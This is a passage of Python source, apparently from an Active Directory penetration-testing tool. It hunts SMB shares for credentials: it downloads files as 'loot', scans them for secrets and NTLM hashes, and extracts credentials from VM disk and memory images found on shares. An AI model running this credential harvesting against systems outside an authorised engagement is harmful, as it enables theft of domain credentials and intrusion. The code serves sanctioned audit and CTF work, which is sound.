    """Run deterministic share secret search via chosen backend."""
    return _run_post_mapping_deterministic_share_scan_sequence(
        shell=shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        backend=backend,
        ai_configured=ai_configured,
    )


def _vm_disks_from_share_tree_map(
    map_data: dict[str, Any],
) -> list[tuple[str, str, str]]:
    """Enumerate VM disk artifacts from a consolidated share-tree map.

    Walks ``map_data["hosts"][host]["shares"][share]["files"][path]`` and returns
    ``(host, share, relative_path)`` for every file whose extension is a VM disk
    image (``classify_vm_artifact == "disk"``). Pure logic over an already-built
    map — no enumeration, so it scales: the lsjson walk was paid once for the whole
    scan (and is cache-reused across re-enumerations of the same share).
    """
    from adscan_internal.services.vm_artifact_service import classify_vm_artifact

    results: list[tuple[str, str, str]] = []
    hosts = map_data.get("hosts") if isinstance(map_data, dict) else None
    if not isinstance(hosts, dict):
        return results
    for host, host_payload in hosts.items():
        shares = host_payload.get("shares") if isinstance(host_payload, dict) else None
        if not isinstance(shares, dict):
            continue
        for share, share_payload in shares.items():
            files = share_payload.get("files") if isinstance(share_payload, dict) else None
            if not isinstance(files, dict):
                continue
            for rel_path in files:
                if classify_vm_artifact(str(rel_path)) == "disk":
                    results.append((str(host), str(share), str(rel_path)))
    return results


def _vm_artifacts_from_share_tree_map(
    map_data: dict[str, Any],
) -> list[tuple[str, str, str, str]]:
    """Enumerate disk AND memory VM artifacts: ``(host, share, relpath, kind)``.

    ``kind`` is ``disk`` (cracked open with dissect, sparse/chain) or ``memory``
    (raw RAM image carved with Volatility 3). Pure logic over the already-built map.
    """
    from adscan_internal.services.vm_artifact_service import classify_vm_artifact

    results: list[tuple[str, str, str, str]] = []
    hosts = map_data.get("hosts") if isinstance(map_data, dict) else None
    if not isinstance(hosts, dict):
        return results
    for host, host_payload in hosts.items():
        shares = host_payload.get("shares") if isinstance(host_payload, dict) else None
        if not isinstance(shares, dict):
            continue
        for share, share_payload in shares.items():
            files = share_payload.get("files") if isinstance(share_payload, dict) else None
            if not isinstance(files, dict):
                continue
            for rel_path in files:
                kind = classify_vm_artifact(str(rel_path))
                if kind in ("disk", "memory"):
                    results.append((str(host), str(share), str(rel_path), kind))
    return results


def _run_deterministic_vm_disk_scan(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None,
    username: str,
    password: str,
) -> int:
    """Discover + extract credentials from VM disk artifacts on the shares.

    Unified across CTF and audit: ensures the consolidated ``share_tree_map.json``
    exists (reusing the SMB-mapping cache, building it once if absent — cheap and
    cached), reads it to find VM disk images WITHOUT re-enumerating, and for each
    reads it SPARSELY over native aiosmb (never downloading the multi-GB image),
    then persists credentials DCSync-style (DC snapshot) / Backup-Operators-style
    (member-server snapshot). Best-effort: never aborts the surrounding scan.
    """
    try:
        from adscan_internal.cli.vm_artifact_credentials import (
            persist_vm_disk_credentials,
        )
        from adscan_internal.services.vm_artifact_service import VMArtifactService
        from adscan_internal.workspaces import read_json_file

        map_abs = domain_path(
            shell._get_workspace_cwd(),
            shell.domains_dir,
            domain,
            shell.smb_dir,
            "rclone",
            "share_tree_map.json",
        )
        if not os.path.isfile(map_abs):
            # The direct scan (CTF) skips mapping; build the map once (cache-aware).
            run_smb_share_tree_mapping_with_share_reader(
                shell,
                domain=domain,
                shares=shares,
                username=username,
                password=password,
                hosts=hosts,
                share_map=share_map,
                run_post_mapping_workflow=False,
            )
        if not os.path.isfile(map_abs):
            print_info_debug(
                "VM disk scan: no share-tree map available; skipping VM disk artifacts."
            )
            return 0

        map_data = read_json_file(map_abs) or {}
        artifacts = _vm_artifacts_from_share_tree_map(map_data)
        if not artifacts:
            print_info_debug(
                "VM artifact scan: no VM disk/memory artifacts found on mapped shares."
            )
            return 0

        service = VMArtifactService()
        stored_total = 0
        for host, share, rel_path, kind in artifacts:
            host_fqdn = _normalize_smb_host_for_resolution(host, domain) or host
            if kind == "memory":
                extraction = service.extract_from_smb_memory(
                    shell=shell,
                    domain=domain,
                    host=host_fqdn,
                    share=share,
                    source_path=rel_path,
                    auth_username=username,
                    auth_password=password,
                )
            else:
                extraction = service.extract_from_smb_disk(
                    shell=shell,
                    domain=domain,
                    host=host_fqdn,
                    share=share,
                    source_path=rel_path,
                    size=None,  # resolved via native aiosmb stat (map size is human-formatted)
                    auth_username=username,
                    auth_password=password,
                )
            persist_result = persist_vm_disk_credentials(
                shell,
                domain=domain,
                host=host_fqdn,
                source_label=f"\\\\{host}\\{share}\\{rel_path}",
                extraction=extraction,
            )
            stored_total += int(getattr(persist_result, "stored", 0) or 0)
        return stored_total
    except Exception as exc:  # noqa: BLE001 - VM disk scan must never abort the share scan
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning_debug(f"VM disk artifact scan failed (non-fatal): {exc}")
        return 0


def _run_post_mapping_deterministic_share_scan_sequence(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    backend: str,
    ai_configured: bool = False,
) -> dict[str, Any]:
    """Run staged deterministic SMB analysis using a backend-specific runner."""
    phase_sequence = get_production_sensitive_scan_phase_sequence()
    if not phase_sequence:
        return {"completed": False, "credential_findings": 0, "phases_run": []}
    staged_result = _run_staged_smb_sensitive_scan(
        shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        backend=backend,
        ai_configured=ai_configured,
        prepare_backend_context=_prepare_post_mapping_deterministic_rclone_context,
        run_phase=_run_sensitive_scan_phase_with_backend,
        print_completion_summary=_print_deterministic_rclone_completion_summary,
        should_run_phase=_should_run_credential_phase,
        should_run_heavy_phase=_should_continue_with_heavy_artifact_analysis,
    )

    # VM disk artifacts (.vhd/.vmdk/.vhdx/.vdi/.avhdx): discovered from the same
    # consolidated share-tree map (built once, cache-reused — unified for CTF and
    # audit), read sparsely over native aiosmb, and persisted DCSync-style. Runs
    # after the byte-based phases; never aborts the surrounding scan.
    vm_disk_stored = _run_deterministic_vm_disk_scan(
        shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
    )
    if vm_disk_stored and isinstance(staged_result, dict):
        staged_result["vm_disk_credentials"] = vm_disk_stored
        staged_result["credential_findings"] = (
            int(staged_result.get("credential_findings", 0) or 0) + vm_disk_stored
        )
    return staged_result


def _normalize_smb_host_for_resolution(host: str, domain: str) -> str:
    """Convert an attack-graph node id into a DNS-resolvable SMB host.

    Attack-graph nodes use AD identity format (``SRV-AIS$@AIS.LOCAL``) where:
      - the ``$`` suffix is the sAMAccountName convention for computer accounts
        and is **not** part of the DNS name;
      - the ``@AIS.LOCAL`` suffix is the realm and never a DNS suffix here.

    Returns an FQDN when the short hostname is not already qualified.
    """
    candidate = host.split("@", 1)[0].strip()
    if candidate.endswith("$"):
        candidate = candidate[:-1]
    if not candidate:
        return ""
    if "." in candidate:
        return candidate
    domain_clean = domain.strip().rstrip(".")
    return f"{candidate}.{domain_clean}" if domain_clean else candidate


def resolve_connectable_share_host(
    host_label: str, host_ip: str | None, domain: str
) -> str:
    """SSOT for the CONNECTABLE SMB host of a share-exposure row.

    A graph-derived row's ``host`` is the computer's DISPLAY label
    (``HOST$@REALM``), which does NOT SMB-connect. Resolution order, most robust
    first:

    1. ``host_ip`` — the node's collected IP / DNS hostname (DNS-INDEPENDENT: works
       even when the container cannot resolve AD names). Preferred.
    2. the FQDN derived from the AD-identity label
       (:func:`_normalize_smb_host_for_resolution`, ``HOST$@REALM`` → ``host.realm``)
       — DNS-dependent fallback for rows without a collected IP.
    3. the raw label, last resort.

    Used by BOTH the read credential-hunt and the write bait/capture so neither
    ever authenticates against the non-routable account-principal string
    (the audit LOGON_FAILURE / connection-failure bug). Live-enumerated rows whose
    ``host`` is already an IP fall straight through (2)/(3) unchanged.
    """
    ip = str(host_ip or "").strip()
    if ip:
        return ip
    label = str(host_label or "").strip()
    return _normalize_smb_host_for_resolution(label, domain) or label


def run_smb_share_credential_hunt(
    shell: Any,
    *,
    domain: str,
    targets: list[dict[str, str]],
    username: str | None = None,
    credential: str | None = None,
) -> dict[str, Any]:
    """Scan selected SMB shares for credentials from the attack paths context.

    Args:
        shell: ADscan shell context.
        domain: Target domain name.
        targets: List of {"host": "<host[@domain]>", "share": "<share>"} dicts.
        username: Principal to loot AS — MUST be the one whose effective READ
            access selected these shares (the assessed user), not the domain's
            active credential. Falls back to ``domain_data`` only when absent
            (the all-users Phase 7 path). Looting as a principal that lacks read
            access yields permission-denied and silently misses embedded creds.
        credential: That principal's secret (password). Falls back with username.

    Returns:
        Result dict with at least "completed" and "credential_findings" keys.
    """
    from adscan_internal.services.ai_backend_availability_service import (
        AIBackendAvailabilityService,
    )

    # Username and secret from the SAME principal (pairing SSOT): an explicit
    # username never borrows the domain's active password.
    from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
        resolve_principal_secret_pair,
    )

    username, password = resolve_principal_secret_pair(
        getattr(shell, "domains_data", {}), domain=domain, username=username, secret=credential
    )
    if not username or not password:
        print_warning("No domain credentials available — cannot scan shares for credentials.")
        return {"completed": False, "credential_findings": 0, "phases_run": []}

    # Preserve the caller's exact host<->share pairing as a share_map instead of
    # flattening into separate hosts/shares sets. Without it,
    # _resolve_share_host_share_targets() has no per-host membership to work
    # from and falls back to a full hosts x shares cross-product — hitting
    # hosts for shares they never actually exposed (STATUS_BAD_NETWORK_NAME
    # storms, wasted engagement time). Every pair here already passed the
    # caller's effective-READ-access filter (share_exposure_phase.py), so a
    # constant "READ" marker is sufficient — _resolve_share_host_share_targets
    # only checks for "read"/"write" substrings, it never needs the exact level.
    share_map: dict[str, dict[str, str]] = {}
    for t in targets:
        # SSOT connectable-host resolution: prefer the collected IP (host_ip,
        # DNS-independent), fall back to the FQDN derived from the HOST$@REALM
        # label. Shared with the write bait/capture path.
        normalized_host = resolve_connectable_share_host(
            t.get("host", ""), t.get("host_ip"), domain
        )
        share_name = str(t.get("share") or "").strip()
        if not normalized_host or not share_name:
            continue
        share_map.setdefault(normalized_host, {})[share_name] = "READ"

    # Engagement scope on the connectable hosts, before anything is mapped or
    # downloaded. The share reader asks the scope again per host before contact.
    _, share_map = _share_targets_in_scope(
        shell, domain=domain, hosts=None, share_map=share_map, what="SMB share hunt"
    )
    share_map = share_map or {}

    hosts = sorted(share_map.keys())
    shares = sorted({share_name for host_shares in share_map.values() for share_name in host_shares})
    if not hosts or not shares:
        return {"completed": False, "credential_findings": 0, "phases_run": []}

    availability = AIBackendAvailabilityService().get_availability()
    return _run_post_mapping_deterministic_share_scan_sequence(
        shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        backend=_SHARE_BACKEND_DIRECT,
        ai_configured=availability.configured,
    )


def _print_deterministic_rclone_completion_summary(
    *,
    backend_context: dict[str, Any] | None,
) -> None:
    """Print one final production summary for deterministic rclone runs."""
    if not backend_context or backend_context.get("mode") not in {"direct", "mapped"}:
        return
    loot_root_rel = str(backend_context.get("loot_root_rel", "") or "").strip()
    if not loot_root_rel:
        return
    print_info(
        "Deterministic share analysis completed. "
        f"Loot root: {mark_sensitive(loot_root_rel, 'path')}."
    )


def _prepare_post_mapping_deterministic_rclone_context(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    backend: str,
) -> dict[str, Any]:
    """Prepare shared rclone state once for one production deterministic run."""
    mode = "mapped" if backend == _SHARE_BACKEND_MAPPED else "direct"
    workspace_cwd = shell._get_workspace_cwd()
    run_id = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    run_folder = f"{run_id}_{_slugify_token(username)}_{mode}"
    run_root_abs = domain_path(
        workspace_cwd,
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "deterministic",
        run_folder,
    )
    loot_root_abs = os.path.join(run_root_abs, "phases")
    os.makedirs(loot_root_abs, exist_ok=True)
    loot_root_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "deterministic",
        run_folder,
        "phases",
    )
    rationale = "Audit traceability" if mode == "mapped" else "CTF speed"
    print_info(
        "Deterministic backend: "
        f"{mark_sensitive('share reader', 'text')} | Mode: {mark_sensitive(mode, 'text')} "
        f"({mark_sensitive(rationale, 'text')})."
    )
    print_info(
        f"Deterministic share loot root: {mark_sensitive(loot_root_rel, 'path')}."
    )

    context = {
        "completed": True,
        "mode": mode,
        "run_root_abs": run_root_abs,
        "loot_root_abs": loot_root_abs,
        "loot_root_rel": loot_root_rel,
        "aggregate_map_path": None,
    }
    if mode != "mapped":
        return context

    mapping_root_abs = os.path.join(run_root_abs, "mapping")
    run_output_abs = os.path.join(mapping_root_abs, "runs", run_folder)
    aggregate_map_abs = os.path.join(mapping_root_abs, "share_tree_map.json")
    mapping_result = _generate_share_reader_mapping(
        shell=shell,
        domain=domain,
        username=username,
        password=password,
        hosts=hosts,
        shares=shares,
        share_map=share_map,
        run_output_abs=run_output_abs,
        aggregate_map_abs=aggregate_map_abs,
    )
    if not bool(mapping_result.get("success")):
        print_warning(
            "Fresh share mapping for deterministic analysis did not complete successfully."
        )
        return {**context, "completed": False, "mapping_result": mapping_result}
    aggregate_map_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "deterministic",
        run_folder,
        "mapping",
        "share_tree_map.json",
    )
    print_info(
        "Deterministic share mapping prepared at "
        f"{mark_sensitive(aggregate_map_rel, 'path')}."
    )
    context["aggregate_map_path"] = aggregate_map_abs
    context["mapping_result"] = mapping_result
    return context


def _should_continue_with_deeper_sensitive_scan(
    *,
    shell: Any,
    domain: str,
    phase_result: dict[str, Any],
) -> bool:
    """Ask whether deeper deterministic SMB analysis should continue."""
    return _service_should_continue_with_deeper_sensitive_scan(
        shell=shell,
        domain=domain,
        phase_result=phase_result,
    )


def _should_run_credential_phase(
    *,
    shell: Any,
    domain: str,
    phase: str,
    prior_phase_result: dict[str, Any] | None,
) -> bool:
    """Ask whether one credential phase should run."""
    return _service_should_run_credential_phase(
        shell=shell,
        domain=domain,
        phase=phase,
        prior_phase_result=prior_phase_result,
    )


def _should_continue_with_heavy_artifact_analysis(
    *,
    shell: Any,
    domain: str,
) -> bool:
    """Ask whether to run the slowest artifact analysis phase."""
    return _service_should_continue_with_heavy_artifact_analysis(
        shell=shell,
        domain=domain,
    )


def _should_skip_sensitive_scan_prompt_for_ctf_pwned(
    *, shell: Any, domain: str
) -> bool:
    """Return True when CTF SMB follow-up prompts should be skipped entirely."""
    return _service_should_skip_sensitive_scan_prompt_for_ctf_pwned(
        shell=shell,
        domain=domain,
    )


def _run_sensitive_scan_phase_with_backend(
    shell: Any,
    *,
    domain: str,
    phase: str,
    **kwargs: Any,
) -> dict[str, Any]:
    """Run one deterministic sensitive-data phase as a memory-bounded stage.

    The analysis of what the phase copied grows with the client's files, so it
    runs inside the ``share_content_analysis`` stage: past the memory line it
    opens no further file, keeps what it found and declares the rest.
    """
    from adscan_internal.services.share_content_analysis_bounds import (  # noqa: PLC0415
        run_share_content_analysis_bounded,
    )

    result = run_share_content_analysis_bounded(
        shell,
        domain,
        lambda: _run_sensitive_scan_phase_with_backend_unbounded(
            shell, domain=domain, phase=phase, **kwargs
        ),
    )
    return result if isinstance(result, dict) else {"completed": False, "phase": phase}


def _run_sensitive_scan_phase_with_backend_unbounded(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    backend: str,
    phase: str,
    backend_context: dict[str, Any] | None = None,
    analysis_context: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Run one deterministic sensitive-data phase through the share reader."""
    del backend
    if phase in {
        SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
        SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
    }:
        return _run_post_mapping_deterministic_share_secret_scan(
            shell=shell,
            domain=domain,
            shares=shares,
            hosts=hosts,
            share_map=share_map,
            username=username,
            password=password,
            phase=phase,
            backend_context=backend_context or {},
            analysis_context=analysis_context or {},
        )
    return _run_post_mapping_deterministic_rclone_artifact_scan(
        shell=shell,
        domain=domain,
        shares=shares,
        hosts=hosts,
        share_map=share_map,
        username=username,
        password=password,
        phase=phase,
        backend_context=backend_context or {},
    )


def _try_reuse_cached_rclone_credential_phase(
    *,
    shell: Any,
    domain: str,
    phase: str,
    username: str,
    hosts: list[str],
    shares: list[str],
    loot_dir: str,
    cache_paths: dict[str, str],
    cache_enabled: bool,
    cache_entries: list[Any],
    cache_signature: str,
    cache_service: Any,
    analysis_context: dict[str, Any],
) -> dict[str, Any] | None:
    """Return cached credential phase results when the deterministic rclone cache is reusable."""
    if not cache_enabled or not cache_entries:
        return None
    cache_payload = cache_service.load_cache_manifest(
        manifest_path=cache_paths["manifest_path"]
    )
    cache_ok, cache_reason = cache_service.cache_payload_is_reusable(
        manifest_payload=cache_payload,
        expected_signature=cache_signature,
        required_paths=[loot_dir],
    )
    marked_phase_label = mark_sensitive(
        str(get_sensitive_phase_definition(phase).get("label", phase)),
        "text",
    )
    if not cache_ok:
        print_info_debug(
            "Deterministic share phase cache not reused: "
            f"phase={marked_phase_label} reason={mark_sensitive(cache_reason, 'text')}"
        )
        return None
    candidate_files = (
        int(cache_payload.get("candidate_files", 0) or 0)
        if isinstance(cache_payload, dict)
        else 0
    )
    dev_cache_action = _select_dev_cache_action(
        shell=shell,
        title="SMB share phase cache:",
        summary_lines=[
            f"Phase: {str(get_sensitive_phase_definition(phase).get('label', phase))}",
            f"Principal: {username}",
            f"Cache: {cache_paths['cache_root_rel']}",
            f"Candidates: {candidate_files}",
        ],
    )
    if dev_cache_action == "refresh":
        print_info(
            f"Refreshing deterministic share phase {marked_phase_label} because dev mode requested a new run."
        )
        return None
    analysis_engine = _select_loot_credential_analysis_engine(
        shell=shell,
        analysis_context=analysis_context,
        phase=phase,
        phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
        candidate_files=candidate_files,
    )
    review_findings = cache_service.deserialize_grouped_findings(
        dict(cache_payload.get("findings") or {})
        if isinstance(cache_payload, dict)
        else {}
    )
    structured_stats = (
        dict(cache_payload.get("structured_stats") or {})
        if isinstance(cache_payload, dict)
        else {}
    )
    total_findings = (
        int(cache_payload.get("total_findings", 0) or 0)
        if isinstance(cache_payload, dict)
        else 0
    )
    files_with_findings = (
        int(cache_payload.get("files_with_findings", 0) or 0)
        if isinstance(cache_payload, dict)
        else 0
    )
    from adscan_internal.services.windows_loot_cache_service import (
        resolve_loot_cache_age_seconds as _resolve_loot_cache_age,
    )

    cache_age_seconds = _resolve_loot_cache_age(cache_paths["manifest_path"])
    if cache_age_seconds is None:
        cache_generated_at = (
            str(cache_payload.get("generated_at") or "").strip()
            if isinstance(cache_payload, dict)
            else ""
        )
        cache_age_seconds = _resolve_smb_mapping_cache_age_seconds(cache_generated_at)
    cache_age_label = (
        f"{cache_age_seconds:.0f}s old"
        if cache_age_seconds is not None
        else "age unknown"
    )
    print_info(
        "Reusing cached deterministic share phase outputs for "
        f"{marked_phase_label} ({candidate_files} files, {cache_age_label}, "
        f"loot={mark_sensitive(cache_paths['cache_root_rel'], 'path')})."
    )
    if (
        analysis_engine == _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW
        and review_findings
    ):
        shell.handle_found_credentials(
            review_findings,
            domain,
            source_hosts=hosts,
            source_shares=shares,
            auth_username=username,
            source_artifact="automated share content scan (cached)",
        )
    loot_rel = os.path.relpath(loot_dir, shell._get_workspace_cwd())
    ntlm_hash_findings = structured_stats.get("ntlm_hash_findings")
    if isinstance(ntlm_hash_findings, list) and ntlm_hash_findings:
        render_ntlm_hash_findings_flow(
            shell,
            domain=domain,
            loot_dir=loot_dir,
            loot_rel=loot_rel,
            phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
            ntlm_hash_findings=[
                item for item in ntlm_hash_findings if isinstance(item, dict)
            ],
            source_scope=(
                "SMB file NTLM hash findings from "
                f"{str(get_sensitive_phase_definition(phase).get('label', phase))}"
            ),
            fallback_source_hosts=hosts,
            fallback_source_shares=shares,
        )
    structured_files_with_findings = int(
        structured_stats.get("files_with_findings", 0) or 0
    )
    total_files_with_findings = (
        int(files_with_findings) + structured_files_with_findings
    )
    print_info(
        "Deterministic share phase summary: "
        f"phase={marked_phase_label} candidate_files={candidate_files} "
        f"files_with_findings={files_with_findings} "
        f"credential_like_findings={total_findings} "
        f"loot={mark_sensitive(loot_rel, 'path')} "
        f"cache={mark_sensitive('reused', 'text')}"
    )
    if not review_findings and structured_files_with_findings == 0:
        _print_analyzed_no_findings_preview(
            loot_dir=loot_dir,
            loot_rel=loot_rel,
            candidate_files=candidate_files,
            phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
            preview_limit=5,
        )
    return {
        "completed": True,
        "credential_findings": int(total_findings),
        "files_with_findings": int(total_files_with_findings),
        "candidate_files": int(candidate_files),
        "phase": phase,
        "loot_dir": loot_dir,
        "cache_reused": True,
        "ai_attempted": False,
        "ai_success": None,
    }


def _run_rclone_credential_phase_download(
    *,
    shell: Any,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None,
    username: str,
    password: str,
    phase_profile: str,
    loot_dir: str,
    manifest_dir: str,
    cache_enabled: bool,
    cache_paths: dict[str, str],
    backend_context: dict[str, Any],
    max_document_file_size_bytes: int | None,
    disk_budget_bytes: int | None = None,
    review: Any = None,
    ranged_paths: dict[tuple[str, str], list[str]] | None = None,
) -> dict[str, Any]:
    """Download deterministic rclone credential loot for one phase.

    With ``review`` the files are reviewed in memory and only the kept ones land
    in ``loot_dir`` (``services/share_stream_review``).
    """
    if str(backend_context.get("mode", "")) == "mapped":
        from adscan_internal.services.share_mapping_service import ShareMappingService

        aggregate_map_path = str(
            backend_context.get("aggregate_map_path", "") or ""
        ).strip()
        share_mapping_service = ShareMappingService()
        grouped_remote_paths = (
            share_mapping_service.resolve_candidate_remote_paths_from_aggregate(
                aggregate_map_path=aggregate_map_path,
                hosts=hosts,
                shares=shares,
                extensions=get_sensitive_file_extensions(phase_profile),
                max_file_size_bytes=max_document_file_size_bytes,
            )
        )
        for pair, paths in (ranged_paths or {}).items():
            grouped_remote_paths.setdefault(pair, []).extend(paths)
        if cache_enabled:
            shutil.rmtree(loot_dir, ignore_errors=True)
            os.makedirs(loot_dir, exist_ok=True)
        return _run_share_copy_mapped_loot_download(
            shell=shell,
            domain=domain,
            username=username,
            password=password,
            grouped_remote_paths=grouped_remote_paths,
            loot_dir=loot_dir,
            manifest_dir=manifest_dir,
            mostly_small_files=True,
            operation_label="deterministic mapped scan",
            max_size_bytes=max_document_file_size_bytes,
            disk_budget_bytes=disk_budget_bytes,
            review=review,
        )
    target_pairs = _resolve_share_host_share_targets(
        shell=shell,
        domain=domain,
        hosts=hosts,
        shares=shares,
        share_map=share_map,
    )
    return _run_share_copy_loot_download(
        shell=shell,
        domain=domain,
        username=username,
        password=password,
        target_pairs=target_pairs,
        loot_dir=loot_dir,
        extensions=get_sensitive_file_extensions(phase_profile),
        mostly_small_files=True,
        operation_label="deterministic scan",
        review=review,
        max_size_bytes=max_document_file_size_bytes,
        disk_budget_bytes=disk_budget_bytes,
    )


def _share_stream_review_for_phase(
    *,
    shell: Any,
    phase: str,
    loot_dir: str,
    analysis_context: dict[str, Any],
) -> Any:
    """The in-memory review of a credential phase, or ``None`` to copy every file first.

    Files are reviewed in memory (``services/share_stream_review``) when the
    phase's analysis is the deterministic one. The AI analysis reads the whole
    loot tree, so a phase that may run it copies first. The choice is made here,
    before the reads, and the later call reuses it.
    """
    from adscan_internal.services.share_stream_review import (  # noqa: PLC0415
        copy_first_requested,
        credential_phase_review,
    )

    if copy_first_requested():
        return None
    if bool(analysis_context.get("ai_configured")):
        return None
    phase_label = str(get_sensitive_phase_definition(phase).get("label", phase))
    engine = _select_loot_credential_analysis_engine(
        shell=shell,
        analysis_context=analysis_context,
        phase=phase,
        phase_label=phase_label,
        candidate_files=0,
    )
    if engine != _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW:
        return None
    return credential_phase_review(phase, loot_dir)


def _report_share_stream_review(review: Any, *, phase: str) -> None:
    """One debug line: what the in-memory review read, kept and held at most."""
    stats = review.stats
    print_info_debug(
        f"share stream review ({phase}): reviewed_in_memory={stats.files_reviewed} "
        f"copied_classic={stats.files_copied_classic} kept={stats.files_kept} "
        f"kept_for_findings={stats.files_kept_for_findings} "
        f"kept_for_local_passes={stats.files_kept_for_local_passes} "
        f"bytes_reviewed={stats.bytes_reviewed} analysis_s={stats.analysis_seconds:.1f} "
        f"memory_peak_bytes={stats.memory_peak_bytes} "
        f"documents_read_in_ranges={stats.documents_read_in_ranges} "
        f"bytes_read_in_ranges={stats.bytes_read_in_ranges} "
        f"documents_read_whole_large={stats.documents_read_whole_large}"
    )


def _finalize_rclone_credential_phase(
    *,
    shell: Any,
    domain: str,
    phase: str,
    hosts: list[str],
    shares: list[str],
    username: str,
    loot_dir: str,
    candidate_files: int,
    analysis_context: dict[str, Any],
    ai_history_path: str,
    review_findings: dict[str, list[tuple[Any, Any, Any, Any, Any]]],
    structured_stats: dict[str, Any],
    download_result: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Run post-download analysis and render final summary for one rclone credential phase.

    Once everything is reported, the copies that yielded no evidence are deleted
    and the phase's coverage is recorded (:func:`_retain_reviewed_share_content`).
    """
    analysis_result = run_loot_credential_analysis(
        shell,
        domain=domain,
        loot_dir=loot_dir,
        phase=phase,
        phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
        candidate_files=candidate_files,
        analysis_context=analysis_context,
        ai_history_path=ai_history_path,
        precomputed_findings=review_findings,
    )
    combined_findings = dict(analysis_result.findings)
    ai_findings = list(analysis_result.ai_findings)
    ai_attempted = analysis_result.ai_attempted
    ai_success = analysis_result.ai_success
    analysis_engine = analysis_result.analysis_engine
    if ai_attempted:
        analysis_context["ai_attempted"] = True
        analysis_context["ai_success"] = ai_success
    if combined_findings and analysis_engine in {
        _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW,
        _SMB_LOOT_ANALYSIS_ENGINE_BOTH,
    }:
        shell.handle_found_credentials(
            combined_findings,
            domain,
            source_hosts=hosts,
            source_shares=shares,
            auth_username=username,
            source_artifact="automated share content scan",
            analysis_origin=(
                "mixed"
                if analysis_engine == _SMB_LOOT_ANALYSIS_ENGINE_BOTH
                else "secret_review"
            ),
            ai_findings=ai_findings,
        )
    elif combined_findings and analysis_engine == _SMB_LOOT_ANALYSIS_ENGINE_AI:
        shell.handle_found_credentials(
            combined_findings,
            domain,
            source_hosts=hosts,
            source_shares=shares,
            auth_username=username,
            source_artifact="AI share loot analysis",
            analysis_origin="ai",
            ai_findings=ai_findings,
        )
    loot_rel = os.path.relpath(loot_dir, shell._get_workspace_cwd())
    ntlm_hash_findings = structured_stats.get("ntlm_hash_findings")
    if isinstance(ntlm_hash_findings, list) and ntlm_hash_findings:
        render_ntlm_hash_findings_flow(
            shell,
            domain=domain,
            loot_dir=loot_dir,
            loot_rel=loot_rel,
            phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
            ntlm_hash_findings=[
                item for item in ntlm_hash_findings if isinstance(item, dict)
            ],
            source_scope=(
                "SMB file NTLM hash findings from "
                f"{str(get_sensitive_phase_definition(phase).get('label', phase))}"
            ),
            fallback_source_hosts=hosts,
            fallback_source_shares=shares,
        )
    ai_total_findings, ai_files_with_findings = _count_grouped_credential_findings(
        combined_findings
    )
    print_info(
        "Deterministic share phase summary: "
        f"phase={mark_sensitive(str(get_sensitive_phase_definition(phase).get('label', phase)), 'text')} "
        f"candidate_files={candidate_files} "
        f"files_with_findings={ai_files_with_findings} "
        f"credential_like_findings={ai_total_findings} "
        f"loot={mark_sensitive(loot_rel, 'path')} "
        f"analysis_engine={mark_sensitive(analysis_engine, 'text')}"
    )
    structured_files_with_findings = int(
        structured_stats.get("files_with_findings", 0) or 0
    )
    total_files_with_findings = (
        int(ai_files_with_findings) + structured_files_with_findings
    )
    preview_review_paths: list[str] = []
    if not combined_findings and structured_files_with_findings == 0:
        streamed_not_kept = (download_result or {}).get("files_reviewed_in_memory_not_kept")
        preview_review_paths = _print_analyzed_no_findings_preview(
            loot_dir=loot_dir,
            loot_rel=loot_rel,
            candidate_files=candidate_files,
            phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
            preview_limit=5,
            reviewed_in_memory=None if streamed_not_kept is None else int(streamed_not_kept),
        )
    render_ranked_findings_panel(
        findings=list(analysis_result.secret_findings),
        loot_dir=loot_dir,
        phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
    )
    render_files_of_concern_panel(
        indicators=list(analysis_result.indicators),
        loot_dir=loot_dir,
        phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
    )
    retention = _retain_reviewed_share_content(
        shell,
        domain=domain,
        phase=phase,
        loot_dir=loot_dir,
        auth_username=str(username or ""),
        evidence_sources=(
            review_findings,
            combined_findings,
            ai_findings,
            list(analysis_result.secret_findings),
            _structured_evidence_sources(structured_stats),
        ),
        review_sources=(
            list(analysis_result.indicators),
            list(structured_stats.get("review_paths") or []),
            preview_review_paths,
        ),
        download_result=download_result,
    )
    return {
        "completed": True,
        "credential_findings": int(ai_total_findings),
        "files_with_findings": int(total_files_with_findings),
        "candidate_files": int(candidate_files),
        "phase": phase,
        "loot_dir": loot_dir,
        "cache_reused": False,
